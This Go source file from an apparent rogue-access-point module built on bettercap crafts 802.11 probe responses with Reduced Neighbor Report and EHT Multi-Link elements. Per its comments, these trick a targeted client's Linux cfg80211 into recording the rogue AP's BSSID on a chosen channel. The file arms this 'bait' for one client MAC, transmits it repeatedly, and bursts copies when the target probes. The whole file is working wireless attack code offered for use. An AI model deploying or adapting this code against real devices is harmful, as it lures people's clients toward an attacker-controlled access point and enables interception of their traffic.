package rogue

import (
	"bytes"
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"
)

const (
	baitLinkID          = 1
	baitInnerCapability = 0x0003 // non-ESS BSS type
	// A single unprotected probe response can be lost while the client and
	// radio are still settling on a channel, so send a short burst once the
	// target's probe request proves it is scanning, and keep transmitting at a
	// modest rate while armed to cover passive scans of the current channel as
	// well.
	baitSendCopies       = 20
	baitSendInterval     = 5 * time.Millisecond
	baitPeriodicInterval = 25 * time.Millisecond
)

// baitRequest is one armed custom probe response waiting for the target's
// next probe request (or a passive scan window to complete).
type baitRequest struct {
	client        net.HardwareAddr
	targetChannel int
	frame         []byte
	observed      chan struct{}
}

// ranOperatingClass maps a channel to the 20 MHz operating class used in the
// Reduced Neighbor Report entry.
func ranOperatingClass(channel int) (uint8, error) {
	switch {
	case channel >= 1 && channel <= 13:
		return 81, nil
	case channel == 14:
		return 82, nil
	case channel >= 36 && channel <= 48:
		return 115, nil
	case channel >= 52 && channel <= 64:
		return 116, nil
	case channel >= 100 && channel <= 144:
		return 117, nil
	case channel >= 149 && channel <= 161:
		return 118, nil
	case channel == 165:
		return 119, nil
	default:
		return 0, fmt.Errorf("channel %d is not supported in a Reduced Neighbor Report", channel)
	}
}

func appendLE16(dst []byte, v uint16) []byte {
	return append(dst, byte(v), byte(v>>8))
}

// buildBaitIEs builds the RNR + EHT Multi-Link per-STA profile information
// elements that make cfg80211 create a non-ESS BSS entry for innerBSSID on
// the target channel. The frame itself is a normal ESS probe response.
func buildBaitIEs(outerBSSID, innerBSSID net.HardwareAddr, innerSSID []byte, channel int) ([]byte, error) {
	if len(outerBSSID) != 6 || len(innerBSSID) != 6 {
		return nil, fmt.Errorf("invalid BSSID")
	}
	if len(innerSSID) > 32 {
		return nil, fmt.Errorf("SSID is longer than 32 bytes")
	}
	opClass, err := ranOperatingClass(channel)
	if err != nil {
		return nil, err
	}

	// Reduced Neighbor Report: one TBTT entry for the inner BSS/link.
	tbtt := make([]byte, 0, 16)
	tbtt = append(tbtt, 0xff) // TBTT offset not provided
	tbtt = append(tbtt, innerBSSID...)
	tbtt = append(tbtt, 0, 0, 0, 0) // short SSID
	tbtt = append(tbtt, 0x02, 0x80) // same SSID, PSD
	tbtt = append(tbtt, 0)          // MLD ID 0
	tbtt = appendLE16(tbtt, baitLinkID)
	rnr := []byte{201, 20, 0 /* TBTT */, 16, opClass, byte(channel)}
	rnr = append(rnr, tbtt...)

	// Basic Multi-Link element with one complete per-STA profile.
	mleControl := uint16(0x0010 | 0x0020 | 0x0100) // basic, link id, BSS param count, MLD caps
	common := []byte{11}
	common = append(common, outerBSSID...)
	common = append(common, 0, 0) // link id, BSS param change count
	common = appendLE16(common, 1)

	staControl := uint16(0x0010 | 0x0020 | 0x0040 | 0x0080 | (baitLinkID & 0x000f))
	staInfo := make([]byte, 0, 16)
	staInfo = append(staInfo, innerBSSID...)
	staInfo = appendLE16(staInfo, 100)            // beacon interval
	staInfo = append(staInfo, make([]byte, 8)...) // TSF offset
	profile := make([]byte, 0, 2+2+len(innerSSID))
	profile = appendLE16(profile, baitInnerCapability)
	profile = append(profile, 0, byte(len(innerSSID)))
	profile = append(profile, innerSSID...)

	profileBody := make([]byte, 0, 2+1+len(staInfo)+len(profile))
	profileBody = appendLE16(profileBody, staControl)
	profileBody = append(profileBody, byte(1+len(staInfo))) // sta_info_len counts itself
	profileBody = append(profileBody, staInfo...)
	profileBody = append(profileBody, profile...)

	mleBody := make([]byte, 0, 2+len(common)+2+len(profileBody))
	mleBody = appendLE16(mleBody, mleControl)
	mleBody = append(mleBody, common...)
	mleBody = append(mleBody, 0, byte(len(profileBody))) // per-STA profile subelement
	mleBody = append(mleBody, profileBody...)

	mle := []byte{255, byte(1 + len(mleBody)), 107} // extension element, EHT ML
	mle = append(mle, mleBody...)

	out := make([]byte, 0, len(rnr)+len(mle))
	out = append(out, rnr...)
	out = append(out, mle...)
	return out, nil
}

func (ap *RogueAP) buildBaitFrame(client net.HardwareAddr, targetChannel int) ([]byte, string, error) {
	var outer [6]byte
	if _, err := rand.Read(outer[:]); err != nil {
		return nil, "", fmt.Errorf("could not generate bait BSSID: %w", err)
	}
	outer[0] = 0x02 // locally administered, unicast
	if bytes.Equal(outer[:], ap.cfg.BSSID) {
		outer[5] ^= 0x01
	}
	outerBSSID := net.HardwareAddr(outer[:])
	outerSSID := fmt.Sprintf("bait-%02x%02x", outer[4], outer[5])
	innerSSID := ap.SSIDFor(client)
	if innerSSID == "" {
		return nil, "", fmt.Errorf("could not determine SSID for client %s", client)
	}
	ies, err := buildBaitIEs(outerBSSID, ap.cfg.BSSID, []byte(innerSSID), targetChannel)
	if err != nil {
		return nil, "", err
	}
	err, raw := packets.NewDot11ProbeResponseWithRawIEs(
		outerBSSID, client, outerSSID, targetChannel, nil, ap.nextSeq(), ies)
	if err != nil {
		return nil, "", err
	}
	return raw, outerSSID, nil
}

func (ap *RogueAP) armBait(client net.HardwareAddr, targetChannel int) (*baitRequest, error) {
	if !ap.isRunning() {
		return nil, errors.New("rogue AP is not running")
	}
	if len(client) != 6 {
		return nil, fmt.Errorf("invalid client MAC address")
	}
	if targetChannel == ap.Channel() {
		return nil, fmt.Errorf("bait channel must differ from the current rogue channel %d", ap.Channel())
	}
	if _, err := ranOperatingClass(targetChannel); err != nil {
		return nil, err
	}
	if network.Dot11Chan2Freq(targetChannel) == 0 {
		return nil, fmt.Errorf("%d is not a valid wifi channel", targetChannel)
	}
	frame, _, err := ap.buildBaitFrame(client, targetChannel)
	if err != nil {
		return nil, err
	}
	req := &baitRequest{
		client:        append(net.HardwareAddr(nil), client...),
		targetChannel: targetChannel,
		frame:         frame,
		observed:      make(chan struct{}, 1),
	}
	ap.mu.Lock()
	defer ap.mu.Unlock()
	if ap.bait != nil {
		return nil, errors.New("a bait is already armed")
	}
	ap.bait = req
	return req, nil
}

// WaitBait arms a one-shot bait probe response for client and waits up to the
// context deadline. While armed it repeatedly transmits the crafted response
// on the current channel so both active scans (which produce a probe request
// and end the wait early) and passive scans of the current channel are
// covered. It reports whether the target's probe request was observed. The
// response announces targetChannel through its DS and RNR elements.
func (ap *RogueAP) WaitBait(ctx context.Context, client net.HardwareAddr, targetChannel int) (bool, error) {
	req, err := ap.armBait(client, targetChannel)
	if err != nil {
		return false, err
	}
	return ap.waitBait(ctx, req)
}

func (ap *RogueAP) waitBait(ctx context.Context, req *baitRequest) (bool, error) {
	clear := func() {
		ap.mu.Lock()
		if ap.bait == req {
			ap.bait = nil
		}
		ap.mu.Unlock()
	}
	send := func() error {
		err := ap.sendBestEffort(nil, req.frame)
		if err != nil {
			ap.debug("bait probe response failed: %v", err)
		}
		return err
	}

	ticker := time.NewTicker(baitPeriodicInterval)
	defer ticker.Stop()

	sent := 0
	var lastErr error
	if err := send(); err != nil {
		lastErr = err
	} else {
		sent++
	}
	for {
		select {
		case <-req.observed:
			for i := 0; i < baitSendCopies; i++ {
				if err := send(); err != nil {
					lastErr = err
				} else {
					sent++
				}
				if i+1 < baitSendCopies {
					time.Sleep(baitSendInterval)
				}
			}
			clear()
			ap.debug("sent %d bait probe responses to %s for channel %d after probe request", sent, req.client, req.targetChannel)
			if sent == 0 && lastErr != nil {
				return true, lastErr
			}
			return true, nil
		case <-ctx.Done():
			clear()
			if errors.Is(ctx.Err(), context.DeadlineExceeded) {
				if sent == 0 && lastErr != nil {
					return false, lastErr
				}
				if sent == 0 {
					return false, fmt.Errorf("timed out before any bait frame could be sent")
				}
				ap.debug("bait window complete for %s (%d frames sent, no probe request observed)", req.client, sent)
				return false, nil
			}
			return false, ctx.Err()
		case <-ap.done:
			clear()
			return false, errors.New("rogue AP stopped")
		case <-ticker.C:
			if err := send(); err != nil {
				lastErr = err
			} else {
				sent++
			}
		}
	}
}

// handleBait notifies the armed bait when the target probes. It is called
// from the frame loop before normal probe-request handling.
func (ap *RogueAP) handleBait(from net.HardwareAddr) {
	ap.mu.Lock()
	req := ap.bait
	if req == nil {
		ap.mu.Unlock()
		return
	}
	if !bytes.Equal(req.client, from) {
		wanted := req.client
		ap.mu.Unlock()
		ap.debug("probe request from %s while bait is armed for %s", from, wanted)
		return
	}
	ap.mu.Unlock()
	select {
	case req.observed <- struct{}{}:
	default:
	}
}
